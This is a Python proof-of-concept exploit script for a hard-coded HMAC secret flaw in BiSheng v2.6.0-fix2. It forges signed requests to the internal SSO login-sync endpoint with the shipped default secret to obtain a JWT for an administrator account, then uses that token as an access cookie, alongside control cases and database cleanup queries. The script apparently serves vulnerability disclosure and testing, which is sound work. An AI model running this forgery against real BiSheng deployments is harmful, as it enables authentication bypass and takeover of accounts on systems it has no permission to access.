#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 hard-coded gateway HMAC secret allows login-sync JWT forgery (CWE-798, CVSS 9.1)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import hashlib
import hmac
import json
import os
import secrets
import time
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
EXTERNAL_ID = os.environ.get("BISHENG_EXTERNAL_ID", "bisheng-admin")
# Shipped default from docker/bisheng/config/config.yaml:35. This is a public
# default value, not a real credential.
DEFAULT_SECRET = "bisheng-local-hmac-20260422"
LOGIN_SYNC = "/api/v1/internal/sso/login-sync"
MARKER = "BISHENG_MARKER_" + secrets.token_hex(4)

def sign(method, path, raw_body, secret):
    message = (method.upper() + "\n" + path + "\n").encode() + raw_body
    return hmac.new(secret.encode("utf-8"), message, hashlib.sha256).hexdigest()

def send(method, path, body=None, headers=None):
    request = urllib.request.Request(BASE + path, data=body, method=method)
    if body is not None:
        request.add_header("Content-Type", "application/json")
    for key, value in (headers or {}).items():
        request.add_header(key, value)
    try:
        with urllib.request.urlopen(request, timeout=30) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()
    except urllib.error.URLError as exc:
        return -1, repr(exc).encode()

def body_code(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace")).get("status_code")
    except Exception:
        return None

def show(label, status, raw):
    print("[*] %s: HTTP %s body_status_code %s" % (label, status, body_code(raw)))
    print("    " + raw.decode("utf-8", "replace")[:300].replace("\n", " "))

now = int(time.time())
payload = json.dumps(
    {"external_user_id": EXTERNAL_ID, "ts": now},
    separators=(",", ":"),
).encode()
tampered = json.dumps(
    {"external_user_id": EXTERNAL_ID, "ts": now + 3600},
    separators=(",", ":"),
).encode()
print("[*] run marker:", MARKER)

# Case A: no signature header
status, raw = send("POST", LOGIN_SYNC, payload)
show("A no signature", status, raw)

# Case B: signature with a wrong secret
signature = sign("POST", LOGIN_SYNC, payload, "wrong-secret")
status, raw = send("POST", LOGIN_SYNC, payload, {"X-Signature": signature})
show("B wrong secret", status, raw)

# Case C: signature with the shipped default secret
signature = sign("POST", LOGIN_SYNC, payload, DEFAULT_SECRET)
status, raw = send("POST", LOGIN_SYNC, payload, {"X-Signature": signature})
show("C default secret forge", status, raw)
data = {}
try:
    data = json.loads(raw.decode("utf-8", "replace")).get("data") or {}
except Exception:
    pass
token = data.get("token")
print("    user_id:", data.get("user_id"), "token_length:", len(token or ""))

# Case C follow-up: use the forged token as the normal access cookie
if token:
    status, raw = send(
        "GET", "/api/v1/user/info",
        headers={"Cookie": "access_token_cookie=" + token},
    )
    show("C forged JWT /user/info", status, raw)

# Case D: sign one body, send another
signature = sign("POST", LOGIN_SYNC, payload, DEFAULT_SECRET)
status, raw = send("POST", LOGIN_SYNC, tampered, {"X-Signature": signature})
show("D tampered body", status, raw)

# Case E: sign a different path
signature = sign("POST", "/api/v1/departments/sync", payload, DEFAULT_SECRET)
status, raw = send("POST", LOGIN_SYNC, payload, {"X-Signature": signature})
show("E substituted path", status, raw)

print("[*] The login-sync call writes sync state. Cleanup templates:")
print("    SELECT id, action, operator_id, target_type, target_id, create_time FROM bisheng.auditlog WHERE action='user.source_migrated' AND operator_id=0 ORDER BY create_time DESC;")
print("    SELECT id, trigger_type, create_time FROM bisheng.org_sync_log WHERE trigger_type='sso_realtime' ORDER BY create_time DESC;")
print("    Restore bisheng.user.source, update_time, token_version, delete to the pre-test values; delete the bisheng.auditlog and bisheng.org_sync_log rows created by this run; restore the bisheng.user_department rows.")
